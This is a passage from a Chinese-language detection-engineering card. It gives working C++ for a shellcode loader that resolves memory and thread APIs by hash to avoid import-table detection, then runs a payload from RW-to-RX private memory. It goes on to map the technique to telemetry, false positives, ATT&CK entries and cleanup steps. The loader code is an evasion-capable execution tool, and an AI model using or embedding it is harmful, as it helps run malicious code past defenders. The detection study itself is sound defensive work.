                base = nullptr;
                if (logFree) emitLog(1, "INFO", "memory.freed", 0,
                                     "VirtualAlloc region released via resolved VirtualFree",
                                     nullptr, static_cast<long long>(bytes));
            } else if (logFree) {
                emitLog(2, "WARN", "memory.freed", 0, "VirtualFree failed; page reclaimed on process exit");
            }
        }
    }
};
// runPayload 在当前进程内执行自备测试载荷并等待；返回加载器自身退出码 0/1/2/3/4（非线程业务退出码）。
int runPayload(const ApiSet& api, const Options& o, const RuntimeConfig& cfg) {
    std::vector<BYTE> payload = readPayload(cfg.shellFile);  // 未通过大小/路径校验前不分配内存
    ExecGuard guard(api); guard.bytes = payload.size();
    // 第一步分配 RW 页（不是 RWX），便于在写入阶段不暴露可执行私有页
    guard.base = api.alloc(nullptr, guard.bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!guard.base) throwFileError("VirtualAlloc payload", GetLastError());  // guard.base==nullptr，析构无动作
    emitLog(1, "INFO", "memory.allocated", 0, "PAGE_READWRITE private region allocated via resolved VirtualAlloc");
    std::memcpy(guard.base, payload.data(), guard.bytes);  // 纯内存拷贝；payload 向量析构随函数返回释放
    // 第二步把整段从 RW 改为 RX（PAGE_EXECUTE_READ），同时减少可写可执行属性；失败由 guard 释放原页
    DWORD oldProtect = 0;
    if (!api.protect(guard.base, guard.bytes, PAGE_EXECUTE_READ, &oldProtect)) {
        DWORD e = GetLastError();
        if (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS)
            throw CardError(4, "E_PERM", "VirtualProtect RW->RX denied");
        throw CardError(2, "E_INTERNAL", "VirtualProtect RW->RX failed: " + winErr(e));
    }
    (void)FlushInstructionCache(GetCurrentProcess(), guard.base, guard.bytes);  // 普通 kernel32 导入，非敏感内存分配
    emitLog(1, "INFO", "memory.protect_rx", 0, "payload page protection RW->RX completed");
    // 第三步用哈希解析出的 CreateThread 在当前进程内启动线程；入口按 LPTHREAD_START_ROUTINE ABI 调用
    HANDLE t = api.createThread(nullptr, 0, reinterpret_cast<LPTHREAD_START_ROUTINE>(guard.base), nullptr, 0, nullptr);
    if (!t) {
        DWORD e = GetLastError();  // guard.pageIdle 仍为 true，抛异常后析构安全释放页
        if (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS) throw CardError(4, "E_PERM", "CreateThread denied");
        throw CardError(2, "E_INTERNAL", "CreateThread failed: " + winErr(e));
    }
    guard.thread = t; guard.pageIdle = false;  // 自此线程可能正在执行 base，禁止直接释放页
    emitLog(1, "INFO", "thread.created", 0, "payload thread created via resolved CreateThread");
    DWORD w = WaitForSingleObject(guard.thread, o.timeoutMs);  // 静态导入的普通同步 API
    if (w == WAIT_OBJECT_0) {
        DWORD code = 0;
        BOOL got = GetExitCodeThread(guard.thread, &code);
        guard.pageIdle = true;  // 线程已确认退出，内存页不再被执行，可安全释放
        emitLog(1, "INFO", "thread.exited", 0, "payload thread exited; thread_exit_code=" +
                (got ? std::to_string(static_cast<unsigned long>(code)) : std::string("unavailable")));
        guard.cleanup(true);  // 关闭线程句柄并经解析出的 VirtualFree 释放页
        return 0;             // 机制链路完成即返回 E_OK；载荷自身退出码只作信息记录
    }
    if (w == WAIT_TIMEOUT) {
        emitLog(2, "WARN", "thread.timeout", 2, "payload thread still running at timeout; page left until process exit");
        throw CardError(2, "E_TIMEOUT", "payload thread wait timeout");
    }
    throw CardError(2, "E_INTERNAL", "WaitForSingleObject failed or unexpected status");
}
```
条件：见卡头前提；本段只在正式模式（非 `--selftest`/`--resolve-only`/`--print-hashes`）触发，另需 `<SHELLCODE_FILE>` 指向自备且按 Microsoft x64 调用约定自行 `ret` 返回的测试字节，普通用户权限即可在当前进程调用 `VirtualAlloc`/`VirtualProtect`/`CreateThread`（若启用了进程级 ACG/CFG 严格策略，改保护或间接调用可能被系统拒绝，走对应失败分支）。
检测/噪声：本段是主机遥测最密集的段落——① `VirtualAlloc` 产生 `MEM_PRIVATE` 提交页；② 写入非零代码字节后再由 `VirtualProtect` 把私有页从 `PAGE_READWRITE`（`0x04`）改为 `PAGE_EXECUTE_READ`（`0x20`），形成「私有提交可执行页」与典型 `RW→RX` 属性转换（本卡避免常驻 RWX `0x40`，若载荷自带 RWX 变体则另见 RWX 告警）；③ `CreateThread` 在当前进程创建入口落在 `MEM_PRIVATE` 页（无模块名）的新线程。注意：Sysmon 默认**不记录** `VirtualAlloc`/`VirtualProtect` 与当前进程内 `CreateThread`（Sysmon 8 主要是远程线程 `CreateRemoteThread`），这些行为主要依赖 ETW-TI（`NtAllocateVirtualMemory`/`NtProtectVirtualMemory`，需相应权限/PPL）、EDR 用户态 API 遥测、内存扫描（`VirtualQuery` 找 `MEM_PRIVATE` + 可执行保护）与调用栈起始地址落在非模块内存的特征。程序自产 `memory.*`/`thread.*` 日志可与上述时间戳对齐，但可被伪造。

### 12. 哈希常量打印、`run` 编排与 `main` 统一异常出口

本段实现 `--print-hashes` 输出三种算法的目标哈希常量（只打印、不读配置或载荷），`run` 按「命令行 → 可选配置合并 → 本进程敏感 IAT 审计 → 自检 / 仅解析 / 正式执行」顺序编排，并关闭匿名命名空间。全局 `main` 负责捕获 `CardError`、标准异常与未知异常：分别按受控 `code`/`shortCode` 或兜底 `E_INTERNAL`（退出码 2）写一条 `fatal` JSONL 后返回，保证所有失败路径的进程退出码都落在 D02 的 0–4 区间。

```cpp
// API哈希解析加载器.cpp 第 12/12 段：printHashes、run 编排与 main 统一异常出口
// printHashes 向 stdout 输出三种算法各自的目标常量；对编译期选择之外的算法也在运行时算出，便于对照样本。
void printHashes() {
    struct Row { const char* name; const char* lit; bool isModule; };
    const Row rows[] = {
        {"VirtualAlloc", "VirtualAlloc", false}, {"VirtualProtect", "VirtualProtect", false},
        {"CreateThread", "CreateThread", false}, {"VirtualFree", "VirtualFree", false},
        {"kernel32.dll", "kernel32.dll", true}
    };
    const HashAlgo algos[] = {HashAlgo::Djb2, HashAlgo::Ror13, HashAlgo::Fnv1a};
    const char* labels[] = {"djb2", "ror13", "fnv1a"};
    for (int a = 0; a < 3; ++a) {
        std::printf("%-6s", labels[a]);
        for (const Row& r : rows) {
            uint32_t h = r.isModule ? hashModuleAscii(r.lit, algos[a]) : hashAscii(r.lit, algos[a]);
            std::printf(" %s=0x%s", r.name, hex32(h).c_str());
        }
        std::printf("\n");
    }
}
// run 负责整卡流程顺序；所有可预期失败以 CardError 抛出，由 main 统一转退出码与日志。
int run(int argc, char** argv) {
    Options o = parseArgs(argc, argv);
    if (o.printHashes) { printHashes(); return 0; }  // 纯常量查询：不读配置、不查 IAT、不分配内存
    RuntimeConfig cfg = loadConfig(o);               // 四层合并与参数/JSON 校验（此时日志阈值生效）
    requireCleanIat();                               // 静态 IAT 不变式优先于动态解析验证
    if (o.selftest) return runSelftest(o);            // 只读自检路径：无载荷文件读取与内存执行
    ApiSet api = resolveApis(o);                      // 依次解析 VirtualAlloc/VirtualProtect/CreateThread/VirtualFree
    if (o.resolveOnly) {
        emitLog(1, "INFO", "resolve.ok", 0, "API resolution completed without payload execution");
        std::printf("resolve-only ok: resolved=4 no_alloc=1 no_payload_read=1\n");
        return 0;
    }
    return runPayload(api, o, cfg);                   // 正式模式：读自备载荷并在当前进程 RW->RX 执行
}
}  // namespace

// main：进程入口；输入 argc/argv，返回 D02 退出码 0–4；CardError 保留原短码，其余异常统一兜底 E_INTERNAL(2)。
int main(int argc, char** argv) {
    try {
        return run(argc, argv);  // 所有受控业务错误在 run 内以 CardError 抛出
    } catch (const CardError& e) {
        // err 字段组合「短码: 原因」，msg 固定为短句，避免重复堆叠与换行污染 JSONL
        std::string err = std::string(e.shortCode) + ": " + e.detail;
        emitLog(3, "ERROR", "fatal", e.code, "aborted", err.c_str());
        return e.code;
    } catch (const std::exception&) {
        // 如 std::bad_alloc 或 std::string 长度异常等未细分标准异常：不打印 e.what() 以防带本机路径
        emitLog(3, "ERROR", "fatal", 2, "aborted: unexpected C++ exception", "E_INTERNAL: std::exception");
        return 2;
    } catch (...) {
        // SEH 未转为 C++ 异常或其它未知异常兜底：按 E_INTERNAL(2) 退出
        emitLog(3, "ERROR", "fatal", 2, "aborted: unknown exception", "E_INTERNAL: unknown");
        return 2;
    }
}
```
条件：见卡头前提；拼接完整文件后只能用 `/MT` 等正常 CRT 链接选项构建（本卡代码未提供自定义 `_start` 入口），最终链接导入应只有普通 kernel32 导入与 CRT/UCRT 所需导入。
检测/噪声：`main` 的 `fatal` 是进程最后一条自产日志，退出码与其中 `rc` 一致（0–4）；正常返回前匿名命名空间内的局部 RAII 对象（句柄守卫、内存守卫）均已析构清理，进程退出由 Windows 回收剩余用户态栈/堆与任何超时遗留私有页。

## 预期行为与失败分支

本卡证据状态为 `文档核对`：以下行为由代码路径、PE 规范与库内归档源码静态推导，**未在编写机编译、未运行真实 shellcode、未采集 ETW/Sysmon/EDR 遥测**。在 VS 2022 x64 开发者提示符（Windows SDK 10.0.22621）中把第 1–12 段拼成 `API哈希解析加载器.cpp` 后，先跑 `构建：` 命令与 `校验：` 命令确认 `--selftest` 退出 0。正常链路为：配置合并 → 自身 IAT 审计确认四个敏感导入数为 0 → 按模块模式定位 `kernel32.dll` → 用导出名字哈希依次取 `VirtualAlloc`、`VirtualProtect`、`CreateThread` 并额外取清理用 `VirtualFree`（若 EAT 项是转发 RVA 则自动二次解析到目标模块）→ 读自备载荷到 `PAGE_READWRITE` 私有页 → 改为 `PAGE_EXECUTE_READ` → 以 `CreateThread` 在当前进程启动线程并等待 → 线程退出后 `CloseHandle` 并经 `VirtualFree` 释放整区 → 返回 `0`。

最简无害载荷自检可用只含 `ret`（十六进制单字节 `C3`）的自备文件 `payload/shellcode.bin`：它让新线程立即按调用约定返回，`CreateThread` 返回后线程很快退出，加载器日志依次出现 `payload.read`、`memory.allocated`、`memory.protect_rx`、`thread.created`、`thread.exited`（`thread_exit_code` 取决于线程入口 RAX 残留值，因此可能是任意值，属正常现象）、`memory.freed`，最终退出码 `0`。若希望拉长内存页存活窗口以便内存扫描器观察 RX 私有页，可在隔离靶场用**自己编写并审计过**的延时后返回桩，而不必使用 `0xC3` 立即返回桩；不要用不可控来源的样本。

| 场景 | 程序行为与预期输出 | 退出码 | 短码 / 关键日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法与选项说明；不读 JSON、不查 IAT、不读载荷 | 0 | `E_OK`（`parseArgs` 内 `std::exit(0)`，无业务日志） |
| `--print-hashes` | 向 `stdout` 输出三行，分别以 `djb2`、`ror13`、`fnv1a` 开头，列出 `VirtualAlloc`/`VirtualProtect`/`CreateThread`/`VirtualFree`/`kernel32.dll` 的 `0x........` 常量；不读配置或载荷 | 0 | `E_OK`（无业务日志，直接返回 0） |
| `--selftest`（默认宏 `CSKF_HASH_ALGO=0`） | `stdout` 末行输出 `selftest ok: algo=0 resolved=4 iat_sensitive=0 synthetic_forwarder=1 ordinal_only=1 payload_untouched=1`（用算法宏 `1`/`2` 编译时 `algo` 变为 `1`/`2`）；即使 `./payload/shellcode.bin` 不存在也通过 | 0 | `E_OK`（`config.loaded`、`iat.checked`、`module.found`、`api.resolve`×4、`selftest.begin`、`selftest.ok`） |
| `--selftest` 中合成导出测试失败或算法交叉核对不符 | 合成表/哈希实现断言失败，不写目标进程内存、不执行任何解析出的函数 | 3 | `E_VERIFY`（`fatal`，`err` 含 `selftest assertion failed: ...`） |
| 本进程 IAT 含四个敏感导入之一 | 修改代码为静态调用 `VirtualAlloc` 等或在链接参数中意外引入该符号后，`requireCleanIat` 在动态解析前拒绝 | 3 | `E_VERIFY`（`iat.checked` 为 ERROR 且 `sensitive=1..4`，随后 `fatal`） |
| `--resolve-only` | 完成配置合并、IAT 审计与 4 个 API 动态解析；不打开 `shellcode_file`、不分配可执行页、不建线程；`stdout` 打印 `resolve-only ok: resolved=4 no_alloc=1 no_payload_read=1` | 0 | `E_OK`（`api.resolve`×4、`resolve.ok`） |
| `--module-mode gmh` | `kernel32.dll` 跳过 PEB 直接由 `GetModuleHandleW` 取得，其余导出哈希解析不变 | 0（后续分支视载荷而定） | `E_OK`（`module.found` 注明 `via GetModuleHandleW`） |
| PEB `Ldr` 未初始化或模块不在 PEB/GMH 列表，进入 `LoadLibraryExW` 回退 | 调静态导入的 `LoadLibraryExW(module, nullptr, DONT_RESOLVE_DLL_REFERENCES)` 映射模块视图后读取导出表；kernel32 已加载时通常只是拿到句柄 | 视后续解析而定 | `E_OK` 或后续失败码（`module.fallback` 记 `flags=0x00000001`） |
| 目标 API 在 kernel32 中是转发导出（如转发到 KernelBase） | `funcRva` 落在导出目录 `[RVA, RVA+Size)` 内 → 解析 `"MODULE.Name"` → 已加载模块直查或 `LoadLibraryExW(..., 0)` 正常加载 → 递归哈希解析；返回值落在目标模块映像内，`image_backed=1` | 视后续流程而定 | 正常为 `E_OK`（`api.resolve` 的 `names_scanned` 含两模块扫描量；DEBUG 下另有 `export.forward`） |
| 只有序号导出 / 按序号转发（`DLL.#N`） | `NumberOfNames==0` 时按名查找必未命中，但 `lookupByOrdinal` 用 `ordinal - Base` 仍能取 EAT；转发串含 `#N` 时递归按序号分支解析 | 视调用目标而定 | 未命中时 `E_NOT_FOUND`（若指定按哈希查一个无名字的导出） |
| 目标哈希未匹配（例如目标 DLL 改名、哈希算法或大小写口径配错、导出被删） | `lookupByHash` 扫描完 `NumberOfNames` 仍未命中；结构本身合法故 `verifyFault=false` | 1 | `E_NOT_FOUND`（`fatal` 指明未解析出的 API 标签） |
| PE 导出表结构损坏：非 `MZ`/`PE\0\0`、非 PE32+、三张表 RVA+长度越出 `SizeOfImage`、序号项越界、名字无界 NUL | 在解引用越界内存前拒绝；结构问题置 `verifyFault=true` | 3 | `E_VERIFY`（`export table/forwarder invalid for ...`） |
| 转发串非法（含路径符、空目标、超 260 字节无 NUL）或转发环超过 8 跳 | 拒绝继续递归或加载伪造模块路径 | 3 | `E_VERIFY`（`export table/forwarder invalid for ...`） |
| `log_level` 最终值不是 `DEBUG`/`INFO`/`WARN`/`ERROR`，`shellcode_file` 含 `..` 段/控制字符/空/超 260 字符，`--timeout-ms` 不在 1–300000，`--module-mode` 非法或参数缺值/未知 | 在进入动作前拒绝；显式配置文件不存在或是目录同样退出 1 | 1 | `E_ARG`（`fatal`，`rc=1`） |
| 配置文件含 BOM、非 UTF-8、JSON 语法错误、重复键、顶层数组/字符串、空文件、超 1 MiB | 文件层解析失败；默认 `./cskf.json` 仅「不存在」时跳过，其他错误不静默忽略 | 3 | `E_JSON`（`fatal`，`rc=3`） |
| JSON 中 `log_level` 或 `shellcode_file` 值为数字/布尔/对象等非字符串 | 语法解析完成后由 `badType` 分支拒绝 | 3 | `E_VERIFY`（`config field must be string: ...`） |
| 配置/载荷文件读取权限被拒（`ERROR_ACCESS_DENIED`） | 句柄未获得或读取失败，关闭已开句柄后退出；不分配载荷页 | 4 | `E_PERM`（`config read denied` 或 `CreateFileW shellcode: access denied` 等） |
| 载荷文件不存在 / 载荷大小为 0 或 >16 MiB / 读取中文件变短 | 不存在归 `E_NOT_FOUND`；大小越界与短读归校验失败，均发生在分配载荷页之前 | 1 或 3 | `E_NOT_FOUND` / `E_VERIFY` |
| `VirtualAlloc`、`VirtualProtect` 或 `CreateThread` 失败且 `GetLastError` 为 `ERROR_ACCESS_DENIED`/`ERROR_NOACCESS`（如 ACG/进程策略拦截） | 停止后续步骤；若页已分配且尚无运行中线程，`ExecGuard` 析构先 `VirtualFree` 释放再退出 | 4 | `E_PERM`（`memory.freed` 默认 INFO 级别下随析构静默执行，随后 `fatal`） |
| 上述 API 非权限原因失败（资源不足、句柄/参数无效等） | 同上按 `pageIdle` 安全回滚已分配页后退出 | 2 | `E_INTERNAL` |
| 载荷线程在 `--timeout-ms` 内未退出，或 `WaitForSingleObject` 失败 | **不**释放仍可能被线程执行的页、不强杀线程；关闭/保留句柄交进程退出清理，`ExecGuard` 析构确认线程未结束则跳过 `VirtualFree`；随后进程返回并退出，OS 回收全部私有页 | 2 | `E_TIMEOUT`（`thread.timeout` WARN + `fatal`）或 `E_INTERNAL` |

## 对应检测观测

以下观测点结合库内 [PE 检测映射](../../../../检测响应/内存与执行环境/PE格式与加载器/检测映射.md) 第 1、4.2、5 节、[机制与源码拆解](../../../../检测响应/内存与执行环境/PE格式与加载器/机制与源码拆解.md) 第 1.2、2.2、6、7 节、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[T1620 与 T1106 注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md) 整理。本卡未实机采集事件，具体事件字段名、Sysmon 配置覆盖与 EDR 遥测能力以目标 Windows build 与采集器 manifest 为准；库内没有本卡专属 Sigma/YARA 规则条目，**具体规则名与阈值写卡时回填**。

1. **静态 PE 导入表（IAT/INT）精简与「敏感导入缺失」**：
   - **判据**：解析 `DataDirectory[1]` 导入描述符数组及每个描述符的 `OriginalFirstThunk`（INT，`IMAGE_IMPORT_BY_NAME.Name`）或回退 `FirstThunk`（IAT）。本机制的典型特征是导入表**不含** `VirtualAlloc`、`VirtualProtect`、`CreateThread`、`GetProcAddress` 等敏感函数名。清单提到的「或仅剩 `kernel32!LoadLibraryA`」是极简无 CRT / `NODEFAULTLIB` 自举变体的常见形态（常配 `LoadLibraryA` + `GetProcAddress` 两函数自举，或只导入 `LoadLibraryA` 再手工遍历 EAT）。**本卡完整 C++ 教学程序的实际导入集**还包含 `LoadLibraryExW`（清单指定回退）、`GetModuleHandleW`、文件读写（`CreateFileW`/`ReadFile`/`GetFileSizeEx`）、同步与句柄函数（`WaitForSingleObject`/`CloseHandle`/`GetExitCodeThread`/`FlushInstructionCache`）以及 `/MT` CRT 初始化所需的普通 `kernel32.dll`/UCRT 导入；**不含**上述四个敏感函数。用 `dumpbin /imports API哈希解析加载器.exe` 或 pefile 直接核对即可复验，自检程序的 `iat.checked` 也在运行时证明同一不变式。
   - **字符串与哈希常量的区别（重要细节）**：IAT 中没有 `VirtualAlloc` 不代表 `.rdata` 里没有这个明文字符串。本卡为了可读日志标签（`label`）与自审名称比较（`nameIs`），在源码里保留了 `"VirtualAlloc"` 等字面量（用于日志文本与自审，**不**作为 `GetProcAddress` 参数传入解析器）；真实对抗样本往往连 `.rdata` 的 API 名字串也不留。因此静态规则不能同时假设「IAT 干净 + 字符串一定不存在」，也不能反过来用「字符串存在」直接判恶意。更通用的静态特征是：在 `.text`/`.rdata` 中查找编译期嵌入的 **32 位哈希常量的小端 4 字节序列**（先用 `--print-hashes` 取当前构建对应算法的确切十六进制值，再换算成小端字节序列，或写 YARA 用 `uint32(<offset>)` 比较），并叠加「导入表命名导入数很少」「PE 节可写可执行属性或非常规布局」「引用 `gs:[0x60]`（PEB）的机器码模式 `65 48 8B 04 25 60 00 00 00`（`mov rax, gs:[60h]`）」等弱信号联合打分。参考 [PE 检测映射](../../../../检测响应/内存与执行环境/PE格式与加载器/检测映射.md) 的 Y3「最小导入集」方向与 [YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)。误报面：加密壳、安装包自解包器、许可证保护壳、部分反调试/加固的商业软件也会最小化 IAT 或使用哈希常量，需结合签名状态、文件来源与行为链判断，**导入表干净本身不定性恶意**。

2. **内存中循环读取导出表与动态解析的用户态遥测**：
   - **行为形态**：进程内非 Windows 加载器代码在短时间窗口内反复读取 `ntdll.dll`/`kernel32.dll`（或回退后其他模块）映像中的 `IMAGE_EXPORT_DIRECTORY`、`AddressOfNames` 字符串与 `AddressOfNameOrdinals`/`AddressOfFunctions` 数组，做大量整数旋转/乘法/加法并比较 32 位常量，随后把命中项转换为函数指针。本卡默认按 `AddressOfNames` 升序扫描，导出名按字母序排列时 `CreateThread`（`C` 开头）命中较早，`VirtualAlloc`（`V` 开头）接近末尾扫描量更大；若遇到 kernel32 转发项还需再扫目标模块（如 KernelBase）。日志中的 `names_scanned` 即记录这段扫描循环执行了多少次哈希比对。
   - **遥测落点与盲区**：Windows 标准事件日志与 Sysmon **没有**「读取导出表」事件；Sysmon 7（`ImageLoad`）只在模块被映射加载时记录，模块早已加载时的纯内存读 EAT 不产生 Sysmon 7。可见性主要来自：① **EDR 用户态/内核遥测**：对用户态关键 API 埋点或 ETW-TI（`Microsoft-Windows-Threat-Intelligence`）记录后续 `NtAllocateVirtualMemory`/`NtProtectVirtualMemory` 调用及其调用栈，栈中出现非预期模块帧（如未签名加载器 `.text`）且前序伴随密集 EAT 读内存访问；② EDR 对 EAT 页设置保护页/硬件断点或监测跨模块函数地址异常解析（厂商私有实现，覆盖率不一）；③ **EDR 对 `GetProcAddress` 的用户态 hook 会漏掉纯手工 EAT 遍历**——因为整条路径根本不调用 `GetProcAddress`；但这只绕过「hook `GetProcAddress`」这一种监控，若 EDR 是在 `kernel32!VirtualAlloc` 函数序言做 inline hook，手工哈希解析拿到的仍是**同一个函数入口地址**，执行时依旧进入 hook 代码。若 EDR hook 的是 EAT 表项把函数重定向到私有内存跳板，则本卡 `VirtualQuery` 计算出的 `image_backed` 会变成 `0`（返回地址 `Type != MEM_IMAGE`），这本身也可作为 EAT 重定向线索。
   - **误报**：WinDbg/x64dbg 等调试器、`pe-sieve`/内存取证工具、Frida/Detours/MinHook 等钩子框架、部分插件系统或 JIT 也会遍历导出表解析函数。判定时应关联调用线程所在模块的可信签名、路径与后续内存分配/线程行为，而非仅凭「扫了 EAT」。

3. **`MEM_PRIVATE` 可执行页、`RW→RX` 保护翻转与线程起始地址**：
   - **内存分配与页属性**：本卡经哈希解析的 `VirtualAlloc` 分配 `MEM_COMMIT | MEM_RESERVE`、`PAGE_READWRITE`（`0x04`）的 `MEM_PRIVATE` 页，`memcpy` 后用解析出的 `VirtualProtect` 改为 `PAGE_EXECUTE_READ`（`0x20`）。防守方可用 `VirtualQuery` 周期采样或内存扫描工具（如 pe-sieve）观察：`State=MEM_COMMIT`、`Type=MEM_PRIVATE`（非映像支撑，无模块名）、`Protect` 为 `PAGE_EXECUTE_READ` 或 `PAGE_EXECUTE_READWRITE`（其他变体若用 RWX 则 `0x40` 更刺眼）、内容非零且熵/特征符合代码。注意 **RW→RX（`0x04 → 0x20`）与 RWX 分配同样具有可疑性**：合法即时编译（JIT）、JIT 编译器（如 .NET/`clrjit`、V8）与部分加壳解压器也会把私有 RW 页改成 RX，需要排除已知签名运行时并关联线程起点。
   - **遥测事件对应**：① ETW-TI 的内存分配/保护事件（字段常含 `BaseAddress`、`RegionSize`、`NewProtect`、`OldProtect`、`ProcessHandle` 等，随 Windows build 而变；消费端通常要求 Anti-Malware PPL/Light Protection 或厂商相应权限）能直接看到分配与 `RW→RX` 翻转，比轮询 `VirtualQuery` 更不易漏掉短生命周期页；② Sysmon **默认不记录**当前进程的 `VirtualAlloc`/`VirtualProtect` 与 `CreateThread`：Sysmon 8 针对 `CreateRemoteThread`（跨进程线程创建，`SourceImage`/`TargetImage`/`StartAddress`），Sysmon 10 针对跨进程句柄访问，Sysmon 25 针对进程映像篡改；本卡是当前进程操作，正常执行通常**不会**触发这三类事件，不能凭「无 Sysmon 8/10/25」判定无行为。若把同一手法改成向其他进程注入（本卡不包含），才进入 Sysmon 8/10 视野。③ 线程起点：EDR 线程遥测与内核线程通知/调试器中看到的线程 Win32 起始地址落在无模块归属的 `MEM_PRIVATE` 可执行页内（不在任何已加载 `MEM_IMAGE` 区间），这是本卡执行阶段强关联信号；但也可能命中 JIT 代码、线程池或手工映射驱动外用户代码，需要白名单。
   - **进程与文件侧辅助锚点**：Sysmon 1（`ProcessCreate`：`Image`、`CommandLine`、`ParentImage`、`ParentProcessId`、`Hashes`、`SignatureStatus`）与启用命令行审计后的 Security 4688 记录加载器进程启动及命令行（例如 `--shellcode-file`、`--config`、`--selftest` 参数）；若回退路径通过 `LoadLibraryExW` 首次加载了某个未加载模块，会有 Sysmon 7（`ImageLoad`：`ImageLoaded`、`Signed`、`Image`）与 ETW `ImageLoad`（注意 `DONT_RESOLVE_DLL_REFERENCES` 映射新模块是否产生完整映像加载回调取决于加载器路径与版本，不把它当作必然事件）。若测试前把 `shellcode.bin` 写入磁盘，文件创建会有 Sysmon 11（`FileCreate`）或 EDR 文件事件；本卡程序只读该文件。由于本卡正常路径在线程退出后立刻 `VirtualFree`，若载荷像单字节 `ret` 桩一样瞬时结束，事后内存扫描看不到已释放页，只有窗口内内存扫描或 ETW-TI/EDR API 遥测能稳定捕获——这是防守方做实验设计时最容易误判的「时间窗口」因素。

4. **用户态钩子与哈希解析的边界（防守视角）**：
   - 只 hook `GetProcAddress`/`LdrGetProcedureAddress` 无法拦截本卡的直接 EAT 遍历，也无法让本卡的 IAT 审计看到 `GetProcAddress` 调用。
   - hook 目标函数**代码序言**（如 inline hook `VirtualAlloc`）对哈希解析拿到的地址同样生效，因为两者都指向同一导出入口；除非 EAT 项本身被改写或样本额外做代码序言扫描绕过 hook（本卡**不做** prologue 扫描或 `+0xNN` 偏移跳 hook，保持最小机制口径）。
   - PEB/Ldr 被隐藏模块（`InMemoryOrderLinks` 断链）会让 PEB 查找失败而转入 GMH/`LoadLibraryExW` 回退，防守方会看到 `module.fallback` 或模块列表与磁盘/内存视图不一致；`LoadLibraryExW(..., DONT_RESOLVE_DLL_REFERENCES)` 若新映射了模块，还可能带来「模块已映射但 `DllMain`/导入未初始化、常规工具句柄或模块列表语义异常」的取证特征。对这类回退，Sysmon 7 是否出现与模块是否原本已加载相关，需对照进程内现有模块列表判断。

5. **ATT&CK 回填与关联检测入口**：
   - **T1027.007**（Obfuscated Files or Information: Dynamic API Resolution，<https://attack.mitre.org/techniques/T1027/007/>）：本卡最直接对应的技术。以哈希替代 API 名称、在运行期遍历导出表动态解析函数地址，减少导入表与明文字符串的静态暴露，同时仍是运行时执行链的一环。
   - **T1106**（Native API，<https://attack.mitre.org/techniques/T1106/>）：清单指定回填项。精确口径说明：本卡解析的 `VirtualAlloc`/`VirtualProtect`/`CreateThread` 是 kernel32 导出的 **Win32 API**（内部再调 `ntdll` 原生函数），并不是直接解析 `NtAllocateVirtualMemory` 等 ntdll Native API；T1106 在这里对应「通过运行时直接解析/调用操作系统本机接口完成内存与线程动作、绕过高层库接口」的广义用法。若变体改为按哈希直接解析 `ntdll!NtAllocateVirtualMemory`、`ntdll!NtProtectVirtualMemory`、`ntdll!NtCreateThreadEx`（以及跨进程版本），与 T1106 的直接 Native API 语义更贴合，跨进程注入还会涉及 T1055（Process Injection）相关子技术；内存反射执行链的相邻测试说明见库内 [T1620 与 T1106 注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)。
   - 规则与映射入口：主机事件字段与采集配置核对见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)（适合写「IAT 异常的 EXE 进程创建 + 短时间内无可信模块起点的线程/私有可执行页告警」等跨源关联，而非单条进程创建命令行正则）与 [YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)；本机制专属检测映射参照 [PE 检测映射](../../../../检测响应/内存与执行环境/PE格式与加载器/检测映射.md) 第 1、4、5 节（其中 API/模块解析行与 Y3 最小导入集行与本卡对应，专属规则名与阈值**写卡时回填**）。

## 清理与回滚

本卡未在编写环境编译或运行程序，也未修改系统状态。以下清理步骤面向在隔离虚拟机/一次性目录实际拼接编译与运行后的环境；本程序本身不写注册表、不创建服务或计划任务、不改防火墙/证书、不监听端口、不修改 System32 或其他磁盘文件（除调用方 shell 主动重定向 `stderr`/`stdout` 产生的日志文件外）。

- **程序内自动回滚与超时边界**：正常路径在线程 `WAIT_OBJECT_0` 退出后关闭线程句柄并调用解析出的 `VirtualFree(base, 0, MEM_RELEASE)` 释放整片 `MEM_PRIVATE` 页；`VirtualProtect`、`CreateThread` 失败抛出时 `pageIdle` 仍为 `true`，`ExecGuard` 析构同样关闭已开句柄并释放页。超时（`E_TIMEOUT`）时程序**故意不释放**仍可能被线程执行的代码页，也不强杀线程；进程从 `main` 返回退出码 2 后，Windows 内核随进程地址空间销毁回收全部私有页和剩余句柄。因此超时后先确认测试进程已退出，再判断页是否仍存在（进程都退出了，页必已不存在）。
- **删除编译与测试文件（仅删自建目标文件，勿用宽泛通配删目录）**：在实验目录的 PowerShell 中执行（文件名与 `构建：` 输出一致；源码若另有拼接副本一并列入明确文件名）：
  ```powershell
  Remove-Item -LiteralPath '.\API哈希解析加载器.exe', '.\API哈希解析加载器.obj' -Force -ErrorAction SilentlyContinue
  Remove-Item -LiteralPath '.\cskf.json', '.\run.jsonl' -Force -ErrorAction SilentlyContinue
  Remove-Item -LiteralPath '.\payload\shellcode.bin' -Force -ErrorAction SilentlyContinue
  ```
  若不再需要测试目录，可在确认为空且路径就是本次实验专用目录后用 `Remove-Item -LiteralPath '.\payload'` 删除空的 `payload` 目录，以及删除实验用的 `API哈希解析加载器.cpp` 临时拼接源码。仓库正式交付只保留本卡 `.md` 文档；不得把 `.exe`、`.obj`、`.bin` 测试载荷、`cskf.json` 或运行日志提交入库。若重定向日志含有模块名与实验时序，按实验中间数据处理，不外发。
- **清除测试环境变量**：若在当前 shell 临时设置过 `CSKF_CONFIG`、`CSKF_LOG_LEVEL` 或 `CSKF_SHELLCODE_FILE`，PowerShell 执行 `Remove-Item -LiteralPath Env:CSKF_CONFIG,Env:CSKF_LOG_LEVEL,Env:CSKF_SHELLCODE_FILE -ErrorAction SilentlyContinue`（或逐条 `Remove-Item Env:CSKF_CONFIG`）；cmd 用 `set CSKF_CONFIG=` 等置空。复验 `Get-ChildItem Env:CSKF_*` 无本次测试残留（若宿主环境本来就有其它项目的 `CSKF_*` 变量，只清自己设置的那几项，不要批量清空他人变量）。
